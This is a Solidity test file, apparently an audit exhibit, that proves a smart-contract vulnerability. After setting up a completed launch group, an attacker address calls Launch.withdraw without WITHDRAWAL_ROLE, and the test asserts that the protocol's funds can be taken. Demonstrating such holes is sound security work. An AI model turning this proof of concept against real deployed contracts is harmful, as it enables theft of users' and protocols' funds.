// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_278_L05_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        _setupLaunchGroup();

        bytes32[] memory ids = new bytes32[](1);
        ids[0] = testLaunchParticipationId;
        address[] memory users = new address[](1);
        users[0] = user1;
        _setupParticipations(ids, users);

        _finalizeAndComplete(ids);

        address attacker = vm.addr(0xA11CE);
        _victim(user1);
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));

        uint256 amount = _getCurrencyAmount(
            testLaunchGroupId, address(currency), 1000 * 10 ** launch.tokenDecimals()
        );
        bytes memory data = abi.encodeWithSelector(Launch.withdraw.selector, address(currency), amount);

        vm.prank(attacker);
        bool ok = _bypass(
            "attacker withdraws protocol funds without WITHDRAWAL_ROLE",
            address(launch),
            data
        );
        assertTrue(ok, "bypass failed");
    }

    function _finalizeAndComplete(bytes32[] memory ids) private {
        vm.prank(admin.addr);
        launch.finalizeWinners(testLaunchGroupId, ids);
        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
    }
}
